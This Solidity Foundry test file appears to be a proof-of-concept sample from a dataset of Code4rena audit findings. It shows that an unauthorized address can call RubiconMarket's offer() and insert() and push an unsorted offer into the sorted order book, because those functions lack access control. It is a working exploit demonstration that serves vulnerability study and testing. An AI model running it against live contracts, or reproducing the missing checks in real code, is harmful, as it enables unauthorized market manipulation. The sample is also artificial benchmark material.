// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-05-rubicon__M31
// Bug: RubiconMarket.offer(uint256,ERC20,uint256,ERC20) and RubiconMarket.insert(uint256,uint256) lack keeper/authorized access control.
// Test shows an unauthorized user placing an unsorted offer via offer() and inserting it into the sorted book via insert().
pragma solidity ^0.7.6;
pragma abicoder v2;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-05-rubicon/M31_RubiconMarket.sol";

contract MockToken is ERC20 {
    constructor(string memory name_, string memory symbol_) ERC20(name_, symbol_) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

contract RubiconMarket_poc is Test {
    RubiconMarket market;
    MockToken payToken;
    MockToken buyToken;
    address attacker = address(0xBEEF);

    function setUp() public {
        market = new RubiconMarket();
        market.initialize(false, address(this));
        payToken = new MockToken("Pay", "PAY");
        buyToken = new MockToken("Buy", "BUY");
        payToken.mint(attacker, 1000e18);
    }

    function test_offer_and_insert_unauthorized() public {
        vm.startPrank(attacker);
        payToken.approve(address(market), 100e18);

        uint256 id = market.offer(100e18, payToken, 100e18, buyToken);
        assertTrue(market.isActive(id));
        assertFalse(market.isOfferSorted(id));

        bool inserted = market.insert(id, 0);
        assertTrue(inserted);
        assertTrue(market.isOfferSorted(id));
        vm.stopPrank();
    }
}
